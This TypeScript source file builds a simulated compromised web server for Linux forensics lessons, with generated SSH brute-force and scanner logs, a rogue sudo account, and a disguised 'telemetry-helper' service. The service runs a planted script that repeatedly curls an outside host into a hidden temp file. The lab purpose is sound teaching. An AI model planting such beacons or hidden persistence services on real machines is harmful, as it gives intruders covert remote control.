import { random } from '../../src/lib/engines/random.ts';
import { dir, file } from '../../src/lib/engines/shell/fs.ts';
import type { FsNode, Service, World } from '../../src/lib/engines/shell/types.ts';
import { labWorld } from './lab-world.ts';

/**
 * LF-WEB-01, the server behind the Lanternfish customer portal.
 * In the night of 22 January 2027 somebody guesses the password of the account
 * "deploy", creates a second administrator, and leaves a program behind.
 * Each Linux lesson finds one piece of that night. Nothing here is a working attack.
 */
export const intruder = '198.51.100.77';
export const scanner = '192.0.2.91';
const two = (n: number) => String(n).padStart(2, '0');
const at = (sec: number) => `${two(Math.floor(sec / 3600) % 24)}:${two(Math.floor(sec / 60) % 60)}:${two(sec % 60)}`;

/** The sign-in log from the morning of 21 January to 09:00 on 22 January. */
export function authLog(host = 'lf-web-01', attacked = true): string {
  const r = random(2201);
  const lines: [number, string][] = [];
  const DAY = 86_400;
  const add = (sec: number, who: string, text: string) => void lines.push([sec, `Jan ${sec >= DAY ? 22 : 21} ${at(sec % DAY)} ${host} ${who}: ${text}`]);
  let pid = 3100;
  const session = (sec: number, user: string, from: string, how: 'publickey' | 'password', long: number) => {
    const p = `sshd[${(pid += r.int(3, 40))}]`;
    add(sec, p, `Accepted ${how} for ${user} from ${from} port ${r.int(40000, 60000)} ssh2${how === 'publickey' ? ': ED25519 SHA256:Zk3v...' : ''}`);
    add(sec, p, `pam_unix(sshd:session): session opened for user ${user}(uid=${{ 't.zielinski': 1001, 'f.karim': 1002, deploy: 1003, sysupdate: 1004 }[user]}) by (uid=0)`);
    add(sec + long, p, `pam_unix(sshd:session): session closed for user ${user}`);
  };
  const failed = (sec: number, user: string, from: string, exists: boolean) => add(sec, `sshd[${(pid += r.int(1, 4))}]`, `Failed password for ${exists ? '' : 'invalid user '}${user} from ${from} port ${r.int(30000, 60000)} ssh2`);

  for (let h = 7; h < 33; h++) { const p = `CRON[${(pid += r.int(2, 9))}]`; add(h * 3600 + 17 * 60 + 1, p, 'pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)'); add(h * 3600 + 17 * 60 + 2, p, 'pam_unix(cron:session): session closed for user root'); }
  session(8 * 3600 + 742, 't.zielinski', '10.20.10.12', 'publickey', 2710);
  session(9 * 3600 + 1911, 'f.karim', '10.20.10.27', 'publickey', 5402);
  add(9 * 3600 + 2210, 'sudo', '  f.karim : TTY=pts/0 ; PWD=/var/www/portal ; USER=root ; COMMAND=/usr/bin/systemctl reload nginx');
  failed(13 * 3600 + 122, 'f.karim', '10.20.10.27', true);
  session(13 * 3600 + 131, 'f.karim', '10.20.10.27', 'publickey', 3920);
  session(16 * 3600 + 305, 't.zielinski', '10.20.10.12', 'publickey', 611);
  // The ordinary noise of the internet: a few guesses, spread over the day.
  for (const [i, name] of ['oracle', 'admin', 'pi', 'test', 'guest', 'root', 'ftpuser', 'admin', 'postgres', 'root', 'user', 'git', 'root', 'ubnt'].entries()) failed(8 * 3600 + i * 5100 + r.int(0, 900), name, scanner, name === 'root' || name === 'postgres');
  if (attacked) {
    const names = ['root', 'root', 'root', 'admin', 'test', 'deploy', 'ubuntu', 'root', 'postgres', 'deploy'];
    let sec = DAY + 2 * 3600 + 11 * 60 + 3;
    while (sec < DAY + 2 * 3600 + 38 * 60 + 42) { const n = r.pick(names); failed(sec, n, intruder, ['root', 'deploy', 'postgres'].includes(n)); sec += r.int(5, 11); }
    session(DAY + 9531, 'deploy', intruder, 'password', 102);
    add(DAY + 9560, 'sudo', '   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/sbin/useradd -m -s /bin/bash sysupdate');
    add(DAY + 9560, 'useradd[' + (pid += 3) + ']', 'new user: name=sysupdate, UID=1004, GID=1004, home=/home/sysupdate, shell=/bin/bash, from=/dev/pts/1');
    add(DAY + 9581, 'sudo', '   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/sbin/usermod -aG sudo sysupdate');
    session(DAY + 10330, 'sysupdate', intruder, 'password', 371);
    add(DAY + 10382, 'sudo', 'sysupdate : TTY=pts/1 ; PWD=/home/sysupdate ; USER=root ; COMMAND=/usr/bin/systemctl enable --now telemetry-helper');
  }
  session(DAY + 8 * 3600 + 1502, 't.zielinski', '10.20.10.12', 'publickey', 480);
  return lines.sort((a, b) => a[0] - b[0]).map(([, l]) => l).join('\n') + '\n';
}

/** One day of visits to the portal, with a scanner in between that finds something it should not. */
export function accessLog(): string {
  const r = random(2101);
  const out: [number, string][] = [];
  const add = (sec: number, ip: string, path: string, status: number, size: number, agent: string, method = 'GET') => void out.push([sec, `${ip} - - [21/Jan/2027:${at(sec)} +0000] "${method} ${path} HTTP/1.1" ${status} ${size} "-" "${agent}"`]);
  const people = ['10.20.10.14', '10.20.10.18', '10.20.10.27', '203.0.113.77', '198.51.100.14', '198.51.100.201', '192.0.2.18', '192.0.2.33'];
  const pages: [string, number, number][] = [['/', 200, 5123], ['/portal', 200, 8410], ['/portal/orders', 200, 12044], ['/static/app.css', 200, 23110], ['/static/logo.svg', 200, 1840], ['/portal/login', 200, 3310], ['/track?id=88213', 200, 4120], ['/favicon.ico', 404, 153], ['/old-prices.html', 404, 153]];
  for (let i = 0; i < 260; i++) { const [p, s, n] = pages[Math.min(pages.length - 1, Math.floor(r.next() ** 1.6 * 10))]!; add(6 * 3600 + r.int(0, 57_000), r.pick(people), p, s, n + (s === 200 ? r.int(0, 400) : 0), 'Mozilla/5.0'); }
  const guesses = ['/admin', '/wp-login.php', '/.env', '/.git/config', '/phpmyadmin', '/backup.zip', '/config.php', '/test', '/old', '/db.sql', '/server-status', '/api/v1/users', '/login.action', '/.ssh/id_rsa', '/console', '/shell.php', '/backup/', '/backup/site.zip', '/backup/db.sql', '/backup/site-2026.tar.gz'];
  let sec = 14 * 3600 + 125;
  for (let k = 0; k < 4; k++) for (const g of guesses) { const hit = g.includes('site-2026'); if (hit && k) continue; add(sec, scanner, `${g}${['', '.old', '.bak', '~'][k]}`, hit ? 200 : g === '/server-status' ? 403 : 404, hit ? 18_244_113 : 153, 'python-requests/2.31'); sec += r.int(0, 2); }
  return out.sort((a, b) => a[0] - b[0]).map(([, l]) => l).join('\n') + '\n';
}

const unit = (about: string, exec: string, user = 'root', extra = '') => file(`[Unit]\nDescription=${about}\nAfter=network.target\n\n[Service]\nExecStart=${exec}\nUser=${user}\nRestart=always\n${extra}\n[Install]\nWantedBy=multi-user.target\n`);
export const helperScript = `#!/bin/bash
# system telemetry, do not remove
while true; do
  curl -s http://198.51.100.66/tasks -o /tmp/.t
  sleep 300
done
`;

type Options = { attacked?: boolean; host?: string; date?: string; home?: Record<string, FsNode>; root?: Record<string, FsNode>; etc?: Record<string, FsNode>; services?: Service[]; tune?: (w: World) => void };

export function webWorld({ attacked = true, host = 'lf-web-01', date = attacked ? 'Fri Jan 22 09:05:12 2027' : 'Thu Jan 21 16:20:12 2027', home = {}, root = {}, etc = {}, services = [], tune }: Options = {}): World {
  const ip = host === 'lf-web-01' ? '10.20.20.30' : '10.20.20.31';
  const log = authLog(host, attacked);
  const own = (owner: string, mode = 0o644, time = 'Jan 11 08:00') => ({ owner, group: owner, mode, time });
  const night = { time: 'Jan 22 02:53' };
  const people = ['root:x:0:0:root:/root:/bin/bash', 'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin', 'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin', 'postgres:x:114:120:PostgreSQL:/var/lib/postgresql:/bin/bash', 'sshd:x:110:65534::/run/sshd:/usr/sbin/nologin', 'trainee:x:1000:1000:Trainee:/home/trainee:/bin/bash', 't.zielinski:x:1001:1001:Tomasz Zielinski:/home/t.zielinski:/bin/bash', 'f.karim:x:1002:1002:Farhan Karim:/home/f.karim:/bin/bash', 'deploy:x:1003:1003:Website updates:/home/deploy:/bin/bash', ...(attacked ? ['sysupdate:x:1004:1004::/home/sysupdate:/bin/bash'] : [])];
  const groups = ['root:x:0:', 'adm:x:4:trainee,t.zielinski', `sudo:x:27:t.zielinski,trainee,deploy${attacked ? ',sysupdate' : ''}`, 'www-data:x:33:', 'postgres:x:120:', 'trainee:x:1000:', 't.zielinski:x:1001:', 'f.karim:x:1002:', 'deploy:x:1003:', 'developers:x:1100:f.karim,deploy', ...(attacked ? ['sysupdate:x:1004:'] : [])];
  const proc = (pid: number, user: string, command: string, start = '08:01', cpu = 0, mem = 0.4, ppid = 1) => ({ pid, ppid, user, cpu, mem, start, command });
  const listen = (local: string, name: string, pid: number) => ({ proto: 'tcp' as const, state: 'LISTEN', local, peer: '0.0.0.0:*', process: `users:(("${name}",pid=${pid}))` });
  const svc = (name: string, about: string, pid: number, user: string, command: string, sockets: Service['sockets'] = [], more: Partial<Service> = {}): Service => ({ name, about, active: true, enabled: true, since: 'Mon 2027-01-11 08:01:12 UTC', unit: `/usr/lib/systemd/system/${name}.service`, procs: [proc(pid, user, command)], sockets, ...more });
  const list: Service[] = [
    svc('ssh', 'OpenBSD Secure Shell server', 760, 'root', 'sshd: /usr/sbin/sshd -D [listener]', [listen('0.0.0.0:22', 'sshd', 760)], { config: '/etc/ssh/sshd_config' }),
    svc('nginx', 'A high performance web server', 801, 'root', 'nginx: master process /usr/sbin/nginx', [listen('0.0.0.0:80', 'nginx', 801), listen('0.0.0.0:443', 'nginx', 801)]),
    svc('postgresql', 'PostgreSQL database server', 905, 'postgres', '/usr/lib/postgresql/16/bin/postgres', [listen('127.0.0.1:5432', 'postgres', 905)]),
    svc('cron', 'Regular background program processing daemon', 731, 'root', '/usr/sbin/cron -f'),
    svc('rsyslog', 'System Logging Service', 640, 'root', '/usr/sbin/rsyslogd -n'),
    svc('systemd-timesyncd', 'Network Time Synchronization', 610, 'root', '/usr/lib/systemd/systemd-timesyncd'),
    ...(attacked && host === 'lf-web-01' ? [svc('telemetry-helper', 'System Telemetry Helper', 41877, 'root', '/bin/bash /opt/.telemetry/helper.sh', [], { since: 'Fri 2027-01-22 02:53:02 UTC', unit: '/etc/systemd/system/telemetry-helper.service', procs: [proc(41877, 'root', '/bin/bash /opt/.telemetry/helper.sh', '02:53', 0.1, 0.2)] })] : []),
    ...services,
  ];
  const w = labWorld({
    host, date, system: `Linux ${host} 6.8.0-51-generic x86_64 GNU/Linux`, groups: ['trainee', 'adm', 'sudo'],
    home,
    etc: {
      passwd: file(`${people.join('\n')}\n`), group: file(`${groups.join('\n')}\n`), hostname: file(`${host}\n`),
      shadow: file(`root:*:20467:0:99999:7:::\nwww-data:*:20467:0:99999:7:::\npostgres:*:20467:0:99999:7:::\ntrainee:$y$j9T$notarealhash1:20467:0:99999:7:::\nt.zielinski:!:20467:0:99999:7:::\nf.karim:!:20467:0:99999:7:::\ndeploy:$y$j9T$notarealhash2:20467:0:99999:7:::\n${attacked ? 'sysupdate:$y$j9T$notarealhash3:20475:0:99999:7:::\n' : ''}`, { mode: 0o640, group: 'shadow' }),
      sudoers: file('Defaults\tenv_reset\nroot\tALL=(ALL:ALL) ALL\n%sudo\tALL=(ALL:ALL) ALL\n@includedir /etc/sudoers.d\n', { mode: 0o440, time: 'Dec 02 10:05' }),
      'sudoers.d': dir({ webteam: file('# Farhan may reload the website settings, and nothing else\nf.karim ALL=(root) NOPASSWD: /usr/bin/systemctl reload nginx\n', { mode: 0o440, time: 'Dec 02 10:31' }) }),
      ssh: dir({ sshd_config: file('# Settings of the SSH server\nPort 22\n#ListenAddress 0.0.0.0\nPermitRootLogin yes\nPasswordAuthentication yes\nPubkeyAuthentication yes\nX11Forwarding yes\nUsePAM yes\nSubsystem sftp /usr/lib/openssh/sftp-server\n', { time: 'Dec 02 10:14' }) }),
      nginx: dir({ 'nginx.conf': file('user www-data;\nworker_processes auto;\n', { time: 'Dec 02 10:20' }), 'sites-enabled': dir({ portal: file('server {\n    listen 443 ssl;\n    server_name portal.lanternfish.example;\n    root /var/www/portal;\n}\n', { time: 'Jan 21 09:36' }) }) }),
      'cron.d': dir({ 'e2scrub_all': file('30 3 * * 0 root test -e /run/systemd/system || /sbin/e2scrub_all_cron\n'), ...(attacked && host === 'lf-web-01' ? { telemetry: file('*/5 * * * * root systemctl start telemetry-helper\n', night) } : {}) }),
      systemd: dir({ system: dir({ ...(attacked && host === 'lf-web-01' ? { 'telemetry-helper.service': (() => { const f = unit('System Telemetry Helper', '/bin/bash /opt/.telemetry/helper.sh'); f.time = 'Jan 22 02:52'; return f; })() } : {}) }) }),
      ...etc,
    },
    root: {
      home: dir({ trainee: dir({ 'welcome.txt': file(`This is ${host}, a copy made for practice.\nNothing you do here can harm the real server.\nType help to see the commands.\n`, own('trainee')), ...home }, own('trainee', 0o750)), 't.zielinski': dir({}, own('t.zielinski', 0o750)), 'f.karim': dir({}, own('f.karim', 0o750)), deploy: dir({ 'update-site.sh': file('#!/bin/bash\n# copies the new version of the portal\nrsync -a /srv/build/ /var/www/portal/\n', own('deploy', 0o755)) }, own('deploy', 0o750)), ...(attacked ? { sysupdate: dir({}, own('sysupdate', 0o750, 'Jan 22 02:39')) } : {}) }),
      opt: dir({ ...(attacked && host === 'lf-web-01' ? { '.telemetry': dir({ 'helper.sh': file(helperScript, { mode: 0o755, time: 'Jan 22 02:52' }) }, { time: 'Jan 22 02:52' }) } : {}) }),
      usr: dir({ bin: dir(Object.fromEntries(['mount', 'passwd', 'su', 'sudo'].map((n) => [n, file('\u007fELF system program', { mode: 0o4755, size: 55_000, time: 'Dec 02 09:58' })]))), sbin: dir({}), local: dir({ bin: dir({}) }), lib: dir({ systemd: dir({ system: dir({ 'ssh.service': unit('OpenBSD Secure Shell server', '/usr/sbin/sshd -D'), 'nginx.service': unit('A high performance web server', '/usr/sbin/nginx -g "daemon off;"'), 'postgresql.service': unit('PostgreSQL database server', '/usr/lib/postgresql/16/bin/postgres', 'postgres'), 'cron.service': unit('Regular background program processing daemon', '/usr/sbin/cron -f'), 'rsyslog.service': unit('System Logging Service', '/usr/sbin/rsyslogd -n'), 'systemd-timesyncd.service': unit('Network Time Synchronization', '/usr/lib/systemd/systemd-timesyncd') }) }) }) }),
      var: dir({
        log: dir({ 'auth.log': file(log, { owner: 'syslog', group: 'adm', mode: 0o640, time: attacked ? 'Jan 22 09:05' : 'Jan 21 16:20' }), nginx: dir({ 'access.log': file(accessLog(), { owner: 'www-data', group: 'adm', mode: 0o640, time: 'Jan 21 21:49' }) }, { owner: 'root', group: 'adm' }) }),
        www: dir({ portal: dir({ 'index.html': file('<h1>Driver portal</h1>\n', own('www-data')), '.env': file('DB_USER=portal\nDB_PASSWORD=notarealpassword\n', { ...own('www-data'), time: 'Dec 02 10:31' }) }, own('www-data', 0o755)) }, own('www-data', 0o755)),
        spool: dir({ cron: dir({ crontabs: dir({ root: file('17 * * * * /usr/local/bin/rotate-reports\n') }, { mode: 0o700 }) }) }), backups: dir({}),
      }),
      ...root,
    },
    interfaces: [{ name: 'eth0', mac: ip.endsWith('30') ? '02:42:0a:14:14:1e' : '02:42:0a:14:14:1f', ip, prefix: 24 }], gateway: '10.20.20.1',
    procs: [proc(1, 'root', '/sbin/init', '08:01', 0, 0.1), proc(412, 'root', '/usr/lib/systemd/systemd-journald'), proc(802, 'www-data', 'nginx: worker process', '08:01', 0.6, 0.9, 801), ...list.filter((s) => s.active).flatMap((s) => s.procs), proc(52010, 'trainee', '-bash', '09:01', 0, 0.2, 760)],
    sockets: [...list.filter((s) => s.active).flatMap((s) => s.sockets), { proto: 'tcp', state: 'ESTAB', local: `${ip}:22`, peer: '10.20.10.60:51188', process: 'users:(("sshd",pid=760))' }],
    services: list,
    packages: { 'openssh-server': { version: '1:9.6p1-3ubuntu13.5', next: '1:9.6p1-3ubuntu13.8', about: 'secure shell server' }, nginx: { version: '1.24.0-2ubuntu7.1', next: '1.24.0-2ubuntu7.4', about: 'small, powerful web server' }, postgresql: { version: '16.4', about: 'database' }, 'libssl3t64': { version: '3.0.13-0ubuntu3.4', next: '3.0.13-0ubuntu3.6', about: 'cryptography library' } },
    firewall: { on: false, incoming: 'deny', rules: [] },
    journal: [...log.trimEnd().split('\n'), ...(attacked && host === 'lf-web-01' ? [`Jan 22 02:53:02 ${host} systemd[1]: Started telemetry-helper.service - System Telemetry Helper.`] : []), `Jan 21 09:36:50 ${host} systemd[1]: Reloaded nginx.service - A high performance web server.`].sort((a, b) => (a.slice(0, 15) < b.slice(0, 15) ? -1 : a.slice(0, 15) > b.slice(0, 15) ? 1 : 0)),
    logins: ['trainee  pts/0        10.20.10.60      Fri Jan 22 09:01   still logged in', 't.zielin pts/0        10.20.10.12      Fri Jan 22 08:25 - 08:33  (00:08)', ...(attacked ? [`sysupdat pts/1        ${intruder}    Fri Jan 22 02:52 - 02:58  (00:06)`, `deploy   pts/1        ${intruder}    Fri Jan 22 02:38 - 02:40  (00:01)`] : []), 't.zielin pts/0        10.20.10.12      Thu Jan 21 16:05 - 16:15  (00:10)', 'f.karim  pts/0        10.20.10.27      Thu Jan 21 13:02 - 14:07  (01:05)'],
    web: { 'http://localhost': { status: 200, headers: { Server: 'nginx/1.24.0 (Ubuntu)', 'Content-Type': 'text/html' }, body: '<h1>Driver portal</h1>\n' } },
  });
  tune?.(w);
  return w;
}
